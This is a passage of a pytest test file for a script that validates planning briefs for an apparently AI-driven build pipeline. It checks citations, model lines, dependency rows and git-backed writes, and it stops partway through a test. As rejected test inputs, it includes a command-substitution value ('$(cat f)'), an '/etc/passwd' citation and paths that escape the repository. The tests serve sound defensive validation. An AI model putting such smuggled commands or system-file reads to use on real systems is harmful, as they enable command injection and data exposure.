"""The plan's brief check: a hard brief's shape, held before its cut is queued.

Each brief written under `tmp_path`. Why: 0083-plan-queues design D1.
"""

import importlib.util
import json
import os
import subprocess
import sys
import tomllib
from pathlib import Path
from types import ModuleType

import pytest
from mflib import brief as schema

_REPO = Path(__file__).resolve().parent.parent
_SCRIPT = _REPO / "skills" / "mf-plan" / "scripts" / "brief_check.py"


def _load(path: Path) -> ModuleType:
    spec = importlib.util.spec_from_file_location("brief_check", path)
    assert spec and spec.loader
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


brief_check = _load(_SCRIPT)

_READY = """\
# Plan queues · a minor · hard · 2026-11-06

**The plan queues its cut.**

At f349aa8, 2026-11-06.

## Decisions
| # | decision | the reason that settled it |
|---|---|---|
| 1 | a check · **Acceptance:** `make gate` | P11 |

## Dependencies

None.

## For the cut
1. **`0083-plan-queues`** · `minor` · after: none · debt: none · decide: recommended
   - models: build opus high · converge opus high · release opus high · cut opus high
   - **Acceptance:** the check halts on a `$(…)` in a command; Verify:
     `grep -n 'x' f` prints a line
"""

_OUT_OF_SHAPE = """\
# Plan queues · a minor · light · 2026-11-05

At --output=x, 2026-11-05.

## Decisions
| # | decision | the reason that settled it |
|---|---|---|
| 1 | a search · Verify: `grep -c $(cat f) x` | P11 |
| 2 | the gate · **Acceptance:** `cd x && make gate` | P11 |

## For the cut

"""

# Built from parts so this file holds no home path (tests/test_guardrails.py).
_HOME_SPAN = "/" + "Users" + "/a/b"
_TABLE = "| item | package | constraint | why |\n|---|---|---|---|\n"


def _write(tmp_path: Path, text: str) -> Path:
    brief = tmp_path / "brief.md"
    brief.write_text(text)
    return brief


def _with_facts(facts: str) -> str:
    return _READY.replace("## Decisions\n", f"## Facts\n{facts}\n## Decisions\n", 1)


def test_a_fact_citing_a_path_and_a_line_is_ready(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    long_sha = "0123456789abcdef0123456789abcdef01234567"
    brief = _write(
        tmp_path,
        _with_facts(
            "- one cite (`skills/x.py:12` at `f349aa8`)\n"
            "- a range, two cites (`tests/a.py:3-9`, `.github/ci.yml:4` at"
            " `f349aa8abc`)\n"
            "- a root file (`./AGENTS.md:1-5` at `f349aa8`)\n"
            "- a wrapped fact whose text\n"
            f"  runs on (`a-b/c_d.e:7` at `{long_sha}`)\n"
        ),
    )
    assert brief_check.main([str(brief)]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    assert brief_check.main(["--facts", str(brief)]) == 0
    assert json.loads(capsys.readouterr().out) == [
        {
            "fact": "one cite",
            "cites": [{"path": "skills/x.py", "start": 12, "end": 12}],
            "sha": "f349aa8",
        },
        {
            "fact": "a range, two cites",
            "cites": [
                {"path": "tests/a.py", "start": 3, "end": 9},
                {"path": ".github/ci.yml", "start": 4, "end": 4},
            ],
            "sha": "f349aa8abc",
        },
        {
            "fact": "a root file",
            "cites": [{"path": "AGENTS.md", "start": 1, "end": 5}],
            "sha": "f349aa8",
        },
        {
            "fact": "a wrapped fact whose text runs on",
            "cites": [{"path": "a-b/c_d.e", "start": 7, "end": 7}],
            "sha": long_sha,
        },
    ]
    # No `## Facts` section holds no fact.
    assert brief_check.main(["--facts", str(_write(tmp_path, _READY))]) == 0
    assert capsys.readouterr().out == "[]\n"


@pytest.mark.slow
def test_a_fact_out_of_grammar_halts(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    cases = (
        "a basename (`AGENTS.md:1` at `f349aa8`)",
        "a bare line (`:12` at `f349aa8`)",
        "a legend (`C:4357-4406` at `f349aa8`)",
        "a parent (`../x/y.py:1` at `f349aa8`)",
        "a dot (`x/./y.py:1` at `f349aa8`)",
        "an absolute path (`/etc/passwd:1` at `f349aa8`)",
        "no sha (`x/y.py:1`)",
        "no at (`x/y.py:1` `f349aa8`)",
        "a short sha (`x/y.py:1` at `f349a`)",
        f"a long sha (`x/y.py:1` at `{'a' * 41}`)",
        "an upper sha (`x/y.py:1` at `F349AA8`)",
        "a trailing sentence (`x/y.py:1` at `f349aa8`) and more.",
        "a bare cite (x/y.py:1 at `f349aa8`)",
        "(`x/y.py:1` at `f349aa8`)",
    )
    # A cite out of the tree is a place outside too, in the whole check alone.
    spans = {cases[3]: "../x/y.py:1", cases[5]: "/etc/passwd:1"}
    for case in cases:
        brief = _write(tmp_path, _with_facts(f"- {case}\n"))
        halt = f"brief: halt — ## Facts: fact 1 — {case}\n"
        place = (
            f"brief: halt — line 8: names a place outside the repository:"
            f" {spans[case]}\n"
            if case in spans
            else ""
        )
        for argv, extra in (([str(brief)], place), (["--facts", str(brief)], "")):
            assert brief_check.main(argv) == 1
            assert capsys.readouterr().out == halt + extra
    # The fact is named by its number, and the one in grammar prints nothing.
    second = _write(
        tmp_path,
        _with_facts("- ok (`x/y.py:1` at `f349aa8`)\n- no (`y.py:2` at `f349aa8`)\n"),
    )
    assert brief_check.main(["--facts", str(second)]) == 1
    assert capsys.readouterr().out == (
        "brief: halt — ## Facts: fact 2 — no (`y.py:2` at `f349aa8`)\n"
    )
    # The brief still needs its `At` line.
    unplaced = _with_facts("- ok (`x/y.py:1` at `f349aa8`)\n").replace(
        "At f349aa8, 2026-11-06.\n", ""
    )
    assert brief_check.main([str(_write(tmp_path, unplaced))]) == 1
    assert capsys.readouterr().out == "brief: halt — no At <sha>, <YYYY-MM-DD>. line\n"


def _with_block(block: str) -> str:
    """Return the ready brief with `block` as a paragraph on line 5."""
    intro = "**The plan queues its cut.**\n\n"
    return _READY.replace(intro, f"{intro}{block}\n\n", 1)


def test_a_brief_with_inside_links_stays_ready(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    block = (
        "See [a](docs/x.md), <https://example.org> and [b](#decisions).\n\n"
        "```\n../x\n```\n\n"
        "    [x]: ../y"
    )
    brief = _write(tmp_path, _with_block(block))
    assert brief_check.main([str(brief)]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"


def test_a_slash_command_and_a_gitignore_line_are_no_path(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    block = (
        "Run `/mf-plan`, keep `/local/`, say `decide: recommended`, cite `facts.py:24`."
    )
    brief = _write(tmp_path, _with_block(block))
    assert brief_check.main([str(brief)]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"


def test_a_brief_naming_a_place_outside_halts(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    cases = {
        "[a](../x)": "../x",
        f"`{_HOME_SPAN}`": _HOME_SPAN,
        "[a](file:///x)": "file:///x",
        "[x]: ../y": "../y",
        "[x]: <~/y>": "~/y",
        "![i](~/p.png)": "~/p.png",
        "<file:///z>": "file:///z",
        "[a](ftp://h/f)": "ftp://h/f",
        "[a](FILE:/x)": "FILE:/x",
        "[a](%2E%2E/x)": "%2E%2E/x",
        "[a](docs/../../x)": "docs/../../x",
        "`~`": "~",
    }
    for case, text in cases.items():
        brief = _write(tmp_path, _with_block(case))
        assert brief_check.main([str(brief)]) == 1
        assert capsys.readouterr().out == (
            f"brief: halt — line 5: names a place outside the repository: {text}\n"
        )
    # A scheme is compared without case, and a URL with `..` in it is a URL.
    inside = "[a](HTTPS://x.org/a/../b) [b](mailto:a@b.org) `//` `/`"
    assert brief_check.main([str(_write(tmp_path, _with_block(inside)))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    # A line is its block's: a table cell and a wrapped paragraph.
    cell = _READY.replace("`make gate` | P11", "`make gate` [a](../x) | P11", 1)
    wrapped = _with_block("one\ntwo [a](../x)")
    for text, line in ((cell, 10), (wrapped, 5)):
        assert brief_check.main([str(_write(tmp_path, text))]) == 1
        assert capsys.readouterr().out == (
            f"brief: halt — line {line}: names a place outside the repository: ../x\n"
        )


def test_the_outside_flag_prints_those_lines_alone(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    ready = _write(tmp_path, _READY)
    assert brief_check.main(["--outside", str(ready)]) == 0
    assert capsys.readouterr().out == ""
    # The brief's other halts stay out of it: no `At` line, a fact out of grammar.
    broken = _with_block(f"[a](../x) `{_HOME_SPAN}`").replace("At f349aa8, ", "At ")
    broken = broken.replace("## Decisions\n", "## Facts\n- x\n\n## Decisions\n", 1)
    brief = _write(tmp_path, broken)
    assert brief_check.main(["--outside", str(brief)]) == 1
    assert capsys.readouterr().out == (
        "brief: halt — line 5: names a place outside the repository: ../x\n"
        f"brief: halt — line 5: names a place outside the repository: {_HOME_SPAN}\n"
    )
    assert brief_check.main(["--outside", str(tmp_path / "missing.md")]) == 2
    assert "brief: cannot check" in capsys.readouterr().out


def test_decided_halts_on_a_dependencies_row(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    row = _READY.replace(
        "None.", _TABLE + "| 0083-plan-queues | left-pad | 1.3.0 | a pad |"
    )
    brief = str(_write(tmp_path, row))
    assert brief_check.main([brief]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    assert brief_check.main(["--decided", brief]) == 1
    assert capsys.readouterr().out == (
        "brief: halt — a package needs the person: 0083-plan-queues left-pad\n"
    )
    none = str(_write(tmp_path, _READY))
    assert brief_check.main(["--decided", none]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"


@pytest.mark.slow
def test_models_prints_the_items_toml(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    def printed(brief: str, slug: str) -> dict[str, object]:
        assert brief_check.main(["--models", str(_write(tmp_path, brief)), slug]) == 0
        return tomllib.loads(capsys.readouterr().out)

    assert (
        brief_check.main(
            ["--models", str(_write(tmp_path, _READY)), "0083-plan-queues"]
        )
        == 0
    )
    assert capsys.readouterr().out == (
        'decide = "recommended"\n\n'
        '[build]\nmodel = "opus"\neffort = "high"\n\n'
        '[converge]\nmodel = "opus"\neffort = "high"\n\n'
        '[release]\nmodel = "opus"\neffort = "high"\n'
    )
    # Every part, a host on a model, a last shadow; the cut part is written nowhere.
    full = _READY + (
        "2. **full** · minor · after: none · debt: none\n"
        "   - models: build codex/gpt-6.1-sol high · converge claude-opus-5-5 high"
        " · release claude-sonnet-5-5 medium · cut claude-opus-5-5 high"
        " · build-moderate claude-sonnet-5-5 high · conformance codex/gpt-6.1-sol"
        " high · adversarial claude/claude-opus-5-5 high · fix claude-opus-5-5"
        " medium · shadow\n"
    )
    assert printed(full, "full") == {
        "build": {
            "model": "gpt-6.1-sol",
            "effort": "high",
            "executor": "codex",
            "moderate": {"model": "claude-sonnet-5-5", "effort": "high"},
        },
        "converge": {
            "model": "claude-opus-5-5",
            "effort": "high",
            "shadow": True,
            "conformance": {
                "model": "gpt-6.1-sol",
                "effort": "high",
                "executor": "codex",
            },
            "adversarial": {
                "model": "claude-opus-5-5",
                "effort": "high",
                "executor": "claude",
            },
            "fix": {"model": "claude-opus-5-5", "effort": "medium"},
        },
        "release": {"model": "claude-sonnet-5-5", "effort": "medium"},
    }
    # A host on fix is written as the fixer table's executor.
    codex = _READY + (
        "2. **codex-fix** · minor · after: none\n"
        "   - models: build a b · converge a b · release a b · cut a b"
        " · fix codex/gpt-6.1-sol medium\n"
    )
    assert printed(codex, "codex-fix")["converge"] == {
        "model": "a",
        "effort": "b",
        "fix": {"model": "gpt-6.1-sol", "effort": "medium", "executor": "codex"},
    }
    # `converge skip` writes no worker table; a checker's skip is `skip = true` alone.
    stations = "build a b · converge a b · release a b · cut a b"
    skipped = _READY + (
        "2. **skipped** · patch · after: none · decide: recommended\n"
        "   - models: build a b · converge skip · release a b · cut a b\n"
        "3. **checked** · patch · after: none\n"
        f"   - models: {stations} · conformance skip · adversarial a b · fix a b\n"
    )
    assert printed(skipped, "skipped") == {
        "decide": "recommended",
        "build": {"model": "a", "effort": "b"},
        "converge": {"skip": True},
        "release": {"model": "a", "effort": "b"},
    }
    assert printed(skipped, "checked") == {
        "build": {"model": "a", "effort": "b"},
        "converge": {
            "model": "a",
            "effort": "b",
            "conformance": {"skip": True},
            "adversarial": {"model": "a", "effort": "b"},
            "fix": {"model": "a", "effort": "b"},
        },
        "release": {"model": "a", "effort": "b"},
    }
    # A line out of shape prints the item's halts and no file.
    bad = _READY + (
        "2. **bad** · major · after: none\n"
        "   - models: build a b · converge a b · release a b · cut a b;c\n"
    )
    assert brief_check.main(["--models", str(_write(tmp_path, bad)), "bad"]) == 1
    assert capsys.readouterr().out.splitlines() == [
        "brief: halt — ## For the cut: item 2 — not a bump: `major`",
        "brief: halt — ## For the cut: item 2 — not a model or effort: `b;c`",
    ]
    # No item of that slug cannot be checked.
    assert brief_check.main(["--models", str(_write(tmp_path, bad)), "nope"]) == 2
    assert capsys.readouterr().out == (
        "brief: cannot check — no item named `nope` in ## For the cut\n"
    )
    # The flag takes a slug, and the slug takes the flag; the two flags exclude.
    brief = str(_write(tmp_path, _READY))
    for argv in (
        ["--models", brief],
        [brief, "0083-plan-queues"],
        ["--facts", "--models", brief, "x"],
    ):
        with pytest.raises(SystemExit) as stop:
            brief_check.main(argv)
        assert stop.value.code == 2
        capsys.readouterr()


def _git_init(tmp_path: Path) -> Path:
    root = tmp_path / "repo"
    root.mkdir()
    subprocess.run(["git", "init", "-q", str(root)], check=True)
    return root.resolve()


@pytest.mark.slow
def test_write_writes_the_items_models_file(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    # Why: 0142-models design D9.
    root = _git_init(tmp_path)
    bad = (
        "2. **bad** · major · after: none\n"
        "   - models: build a b · converge a b · release a b · cut a b\n"
    )
    brief = str(_write(tmp_path, _READY + bad))
    slug = "0083-plan-queues"
    sub = root / "sub"
    sub.mkdir()
    monkeypatch.chdir(sub)
    assert brief_check.main(["--models", brief, slug]) == 0
    printed = capsys.readouterr().out
    assert brief_check.main(["--models", brief, slug, "--write", "0001-a"]) == 0
    said = "brief: wrote .minions/changes/0001-a/models.toml\n"
    assert capsys.readouterr().out == said
    models = root / ".minions" / "changes" / "0001-a" / "models.toml"
    assert models.read_text() == printed
    # An item out of shape writes nothing and exits 1; no item exits 2.
    assert brief_check.main(["--models", brief, "bad", "--write", "0002-b"]) == 1
    assert brief_check.main(["--models", brief, "nope", "--write", "0002-b"]) == 2
    assert not (root / ".minions" / "changes" / "0002-b").exists()
    capsys.readouterr()
    # A failed write, and a word that is no change id, exit 2.
    target = tmp_path / "target.toml"
    target.write_text("keep me\n")
    models.unlink()
    models.symlink_to(target)
    assert brief_check.main(["--models", brief, slug, "--write", "0001-a"]) == 2
    out = capsys.readouterr().out
    assert out.startswith("brief: cannot write — .minions/changes/0001-a/models.toml: ")
    assert target.read_text() == "keep me\n"
    assert brief_check.main(["--models", brief, slug, "--write", "../x"]) == 2
    assert capsys.readouterr().out == "brief: cannot write — not a change id: `../x`\n"
    # The flag goes beside `--models` alone, and writes nothing then.
    for argv in ([brief, "--write", "0003-c"], ["--facts", brief, "--write", "0003-c"]):
        with pytest.raises(SystemExit) as stop:
            brief_check.main(argv)
        assert stop.value.code == 2
        capsys.readouterr()
    assert not (root / ".minions" / "changes" / "0003-c").exists()


def test_write_stops_with_2_when_git_finds_no_repository(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    brief = str(_write(tmp_path, _READY))
    outside = tmp_path / "outside"
    outside.mkdir()
    monkeypatch.chdir(outside)
    monkeypatch.setenv("GIT_CEILING_DIRECTORIES", str(tmp_path))
    argv = ["--models", brief, "0083-plan-queues", "--write", "0001-a"]
    assert brief_check.main(argv) == 2
    out = capsys.readouterr().out
    assert out.startswith("brief: cannot write — fatal: not a git repository"), out
    # A git that cannot start is a failed git too.
    monkeypatch.setenv("PATH", str(tmp_path / "nowhere"))
    assert brief_check.main(argv) == 2
    assert capsys.readouterr().out == "brief: cannot write — git is missing\n"
    assert not (outside / ".minions").exists()


def test_pin_write_asks_git_for_the_common_dir_under_the_runner(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    seen: list[tuple[list[str], dict[str, object]]] = []

    def run(argv: list[str], **kwargs: object) -> subprocess.CompletedProcess[str]:
        seen.append((argv, kwargs))
        return subprocess.CompletedProcess(argv, 0, f" {tmp_path}/main/.git \n", "")

    monkeypatch.setattr(subprocess, "run", run)
    monkeypatch.chdir(tmp_path)
    assert brief_check.write("0001-a", "x = 1\n") == 0
    assert seen == [
        (
            ["git", "-c", "core.fsmonitor=false", "-c", "core.hooksPath=/dev/null"]
            + ["rev-parse", "--path-format=absolute", "--git-common-dir"],
            {
                "cwd": Path(),
                "capture_output": True,
                "encoding": "utf-8",
                "env": {
                    **os.environ,
                    "GIT_NO_LAZY_FETCH": "1",
                    "GIT_NO_REPLACE_OBJECTS": "1",
                },
                "errors": "replace",
                "input": None,
                "timeout": 60,
            },
        )
    ]
    shown = ".minions/changes/0001-a/models.toml"
    assert capsys.readouterr().out == f"brief: wrote {shown}\n"
    written = tmp_path / "main" / ".minions" / "changes" / "0001-a" / "models.toml"
    assert written.read_text() == "x = 1\n"


def test_pin_write_names_the_first_stderr_line_the_exit_a_missing_git_and_a_timeout(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)

    def failing(stderr: str) -> None:
        def run(argv: list[str], **kwargs: object) -> subprocess.CompletedProcess[str]:
            return subprocess.CompletedProcess(argv, 128, "", stderr)

        monkeypatch.setattr(subprocess, "run", run)

    failing("fatal: boom\nmore\n")
    assert brief_check.write("0001-a", "x\n") == 2
    assert capsys.readouterr().out == "brief: cannot write — fatal: boom\n"
    failing("")
    assert brief_check.write("0001-a", "x\n") == 2
    assert capsys.readouterr().out == "brief: cannot write — git exit 128\n"

    def missing(*args: object, **kwargs: object) -> None:
        raise FileNotFoundError(2, "No such file or directory")

    monkeypatch.setattr(subprocess, "run", missing)
    assert brief_check.write("0001-a", "x\n") == 2
    assert capsys.readouterr().out == "brief: cannot write — git is missing\n"

    def slow(*args: object, **kwargs: object) -> None:
        raise subprocess.TimeoutExpired(["git"], 60)

    monkeypatch.setattr(subprocess, "run", slow)
    assert brief_check.write("0001-a", "x\n") == 2
    assert capsys.readouterr().out == "brief: cannot write — git rev-parse timed out\n"
    assert not (tmp_path / ".minions").exists()


def test_write_refuses_a_change_id_with_trailing_text(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _git_init(tmp_path)
    brief = str(_write(tmp_path, _READY))
    monkeypatch.chdir(root)
    for word in ("0001-a x", "0001-a\n", "0001-a-"):
        argv = ["--models", brief, "0083-plan-queues", "--write", word]
        assert brief_check.main(argv) == 2
        assert capsys.readouterr().out == (
            f"brief: cannot write — not a change id: `{word}`\n"
        )
    assert not (root / ".minions").exists()


def test_the_sections_flag_prints_each_section_as_json(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    brief = _write(tmp_path, _READY)
    assert brief_check.main(["--sections", str(brief)]) == 0
    printed = json.loads(capsys.readouterr().out)
    assert printed == brief_check.sections(_READY)
    assert next(iter(printed)).startswith("# Plan queues")
    assert printed["# Plan queues · a minor · hard · 2026-11-06"][1] == (
        "**The plan queues its cut.**"
    )
    assert printed["## Dependencies"] == ["", "None.", ""]
    missing = tmp_path / "missing.md"
    assert brief_check.main(["--sections", str(missing)]) == 2
    assert "brief: cannot check" in capsys.readouterr().out


def test_a_custom_tag_opens_no_section() -> None:
    plain = [heading for heading, _ in brief_check.headed(_READY)]
    # A tag that only starts like a heading ends no section.
    for tag in ("<h12>", "<h2-widget>"):
        text = _READY.replace("\n## Dependencies\n", f"\n{tag}\n\n## Dependencies\n")
        assert [heading for heading, _ in brief_check.headed(text)] == plain
    # A real one does, whatever its case or form.
    for tag in ('<h2 id="x">', "<H1/>"):
        text = _READY.replace("\n## Dependencies\n", f"\n{tag}\n\n## Dependencies\n")
        keys = [heading for heading, _ in brief_check.headed(text)]
        assert keys == [*plain[:2], tag, *plain[2:]]


@pytest.mark.slow
def test_a_hard_brief_is_ready_for_the_cut(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    brief = _write(tmp_path, _READY)
    assert brief_check.main([str(brief)]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    done = subprocess.run(
        [sys.executable, str(_SCRIPT), str(brief)], capture_output=True, text=True
    )
    assert (done.returncode, done.stdout) == (0, "brief: ready for the cut\n")
    # A tenth item, its lines nested three spaces in as the template writes them.
    tenth = _READY + (
        "10. **a-ten** · minor · after: none · debt: none · decide: recommended\n"
        "   - models: build opus high · converge opus high · release opus high"
        " · cut opus high\n"
        "   - **Acceptance:** `make gate` passes\n"
    )
    assert brief_check.main([str(_write(tmp_path, tenth))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    # The unattended cut's line, written right after the list, folds into no head.
    cut = _READY + "Cut 2026-11-07 as 0083-plan-queues at f349aa8.\n"
    assert brief_check.main([str(_write(tmp_path, cut))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    # A package the person approved for an item is a row of the table.
    packages = _READY.replace(
        "None.", _TABLE + "| 0083-plan-queues | left-pad | 1.3.0 | a pad |"
    )
    assert brief_check.main([str(_write(tmp_path, packages))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    # A models line naming hosts, the checker and fixer parts, and a last shadow.
    hosts = _READY.replace(
        "build opus high · converge opus high · release opus high · cut opus high",
        "build claude-opus-5-5 high · converge claude-opus-5-5 high · release"
        " claude-sonnet-5-5 medium · cut claude-opus-5-5 high · conformance"
        " codex/gpt-6.1-sol high · adversarial codex/gpt-6.1-sol high · fix"
        " claude-opus-5-5 high · shadow",
    )
    assert hosts != _READY
    assert brief_check.main([str(_write(tmp_path, hosts))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    # The moderate phases' model, first of the optional parts.
    # Why: 0102-build-per-phase design D6.
    moderate = _READY.replace(
        "cut opus high",
        "cut opus high · build-moderate claude-sonnet-5-5 high · conformance"
        " claude-opus-5-5 high",
    )
    assert moderate != _READY
    assert brief_check.main([str(_write(tmp_path, moderate))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    # A head naming the versions it builds beside.
    beside = _READY.replace(
        "after: none ·", "after: none · beside: [0097-cross-model, 0096-codex-ready] ·"
    )
    assert beside != _READY
    assert brief_check.main([str(_write(tmp_path, beside))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    # A line as long as a checked heading, with no ASCII letter, reads as none.
    other = _READY.replace("its cut.**\n", "its cut.**\nРезультат\n")
    assert other != _READY
    assert brief_check.main([str(_write(tmp_path, other))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"


def _with_phases(*phases: str) -> str:
    listed = "".join(f"- {phase}\n" for phase in phases)
    return _READY.replace(
        "## For the cut\n", f"## Phases\n{listed}\n## For the cut\n", 1
    )


def test_brief_phase_marked_for_a_person_halts(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    brief = _write(tmp_path, _with_phases("1 — Build", "2 — Ship **HUMAN**"))
    assert brief_check.main([str(brief)]) == 1
    assert capsys.readouterr().out == (
        "brief: halt — ## Phases marks a person's phase: - 2 — Ship **HUMAN**\n"
    )


def test_brief_phases_without_one_are_ready(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    brief = _write(tmp_path, _with_phases("1 — Build", "2 — Ship"))
    assert brief_check.main([str(brief)]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    marked = _READY.replace("| 1 | a check", "| 1 | a **HUMAN** check", 1)
    assert marked != _READY
    assert brief_check.main([str(_write(tmp_path, marked))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"


def _with_fenced_phases(*phases: str) -> str:
    listed = "".join(f"{phase}\n" for phase in phases)
    return _READY.replace(
        "## For the cut\n", f"## Phases\n\n```\n{listed}```\n\n## For the cut\n", 1
    )


def test_a_phase_with_no_rating_halts(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    brief = _write(tmp_path, _with_fenced_phases("1  a · hard", "2  b"))
    assert brief_check.main([str(brief)]) == 1
    assert capsys.readouterr().out == (
        "brief: halt — ## Phases: phase 2 has no rating\n"
    )


def test_a_rated_phase_is_ready(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    rated = _with_fenced_phases("1  a · hard", "2  b · moderate")
    assert brief_check.main([str(_write(tmp_path, rated))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    assert "## Phases" not in _READY
    assert brief_check.main([str(_write(tmp_path, _READY))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"


def test_the_planners_template_shows_a_phase_the_reader_reads() -> None:
    """Hold that the planner's `## Phases` template parses to its one example."""
    lines = (_REPO / "skills/mf-plan/SKILL.md").read_text().splitlines()
    start = lines.index("  ## Phases")
    end = lines.index("  ## Not in this")
    assert schema.phases(lines[start + 1 : end]) == [
        ("1", "pin the reader", "moderate")
    ]


def test_the_models_line_takes_build_close(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Hold that build-close follows build-moderate and takes no host."""
    close = "build-close claude-sonnet-5-5 high"
    moderate = "build-moderate claude-sonnet-5-5 high"
    ordered = _READY.replace("cut opus high", f"cut opus high · {moderate} · {close}")
    assert ordered != _READY
    assert brief_check.main([str(_write(tmp_path, ordered))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    swapped = _READY.replace("cut opus high", f"cut opus high · {close} · {moderate}")
    assert brief_check.main([str(_write(tmp_path, swapped))]) == 1
    assert capsys.readouterr().out == (
        f"brief: halt — ## For the cut: item 1 — {schema.MODELS}\n"
    )
    hosted = _READY.replace(
        "cut opus high", "cut opus high · build-close claude/claude-sonnet-5-5 high"
    )
    assert brief_check.main([str(_write(tmp_path, hosted))]) == 1
    assert capsys.readouterr().out == (
        "brief: halt — ## For the cut: item 1 — build-close takes no host:"
        " `claude/claude-sonnet-5-5`\n"
    )


def test_a_models_line_takes_rescue_and_supervise_after_fix(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    parts = "fix claude-opus-5-5 medium · rescue claude-sonnet-5-5 high · supervise"
    ordered = _READY.replace(
        "cut opus high", f"cut opus high · {parts} claude-opus-5-5 high · shadow"
    )
    assert ordered != _READY
    assert brief_check.main([str(_write(tmp_path, ordered))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    assert "rescue" in schema.PARTS and "supervise" in schema.PARTS


def test_a_models_line_out_of_order_or_with_a_host_halts(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    rescue, supervise = "rescue a b", "supervise a b"
    swapped = f"cut a b · {supervise} · {rescue}"
    before_fix = f"cut a b · {rescue} · fix a b"
    lines = (
        swapped,
        before_fix,
        "cut a b · rescue claude/a b",
        "cut a b · supervise codex/a b",
    )
    brief = _READY + "".join(
        f"{n}. **ok** · minor · after: none\n"
        f"   - models: build a b · converge a b · release a b · {line}\n"
        for n, line in enumerate(lines, 2)
    )
    assert brief_check.main([str(_write(tmp_path, brief))]) == 1
    assert capsys.readouterr().out.splitlines() == [
        f"brief: halt — ## For the cut: item 2 — {schema.MODELS}",
        f"brief: halt — ## For the cut: item 3 — {schema.MODELS}",
        "brief: halt — ## For the cut: item 4 — rescue takes no host: `claude/a`",
        "brief: halt — ## For the cut: item 5 — supervise takes no host: `codex/a`",
    ]


def test_an_npm_row_is_checked_at_the_plan(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    item = "0083-plan-queues"
    plain = ("npm:vue | 3.5.43", "npm:@vitejs/plugin-vue | 6.0.1", "left-pad | >=1.3")
    body = _READY.replace(
        "None.", _TABLE + "".join(f"| {item} | {row} | a pad |\n" for row in plain)
    )
    assert brief_check.main([str(_write(tmp_path, body))]) == 0
    assert capsys.readouterr().out == "brief: ready for the cut\n"
    refused = (
        "npm:vue | ^3.5.43",
        "npm:vue | latest",
        "npm:vue@npm:other | 1.0.0",
        "npm:vue | github:vuejs/core",
    )
    body = _READY.replace(
        "None.",
        _TABLE
        + "| 0083-plan-queues | left-pad | 1.3.0 | a pad |\n"
        + "".join(f"| {item} | {row} | a pad |\n" for row in refused),
    )
    assert brief_check.main([str(_write(tmp_path, body))]) == 1
    assert capsys.readouterr().out.splitlines() == [
        f"brief: halt — ## Dependencies row {n} — not an npm package at an exact"
        f" version: {row.replace(' | ', ' ')}"
        for n, row in enumerate(refused, 2)
    ]


@pytest.mark.slow
def test_a_brief_out_of_shape_halts(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    assert brief_check.main([str(_write(tmp_path, _OUT_OF_SHAPE))]) == 1
    assert capsys.readouterr().out.splitlines() == [
        "brief: halt — the title says light: /mf-plan <what> depth=hard from=<brief>",
        "brief: halt — no At <sha>, <YYYY-MM-DD>. line",
        "brief: halt — ## For the cut is empty",
        "brief: halt — no ## Dependencies section",
        "brief: halt — ## Decisions: I19 — `$(…)`: `grep -c $(cat f) x`",
        "brief: halt — ## Decisions: I19 — `cd`: `cd x && make gate`",
    ]
    untitled = _READY.replace(" · hard", "")
    assert brief_check.main([str(_write(tmp_path, untitled))]) == 1
    assert capsys.readouterr().out == "brief: halt — the title names no depth\n"
    # `## Dependencies` is `None.` or a table of item · package · constraint · why.
    neither = (
        "brief: halt — ## Dependencies is neither None. nor a table of"
        " item · package · constraint · why\n"
    )
    # Prose, an empty section, no delimiter row, and a row with a cell too many.
    for section in (
        "left-pad, any version\n",
        "",
        "| item | package | constraint | why |\n| 0083-plan-queues | a | 1 | b |\n",
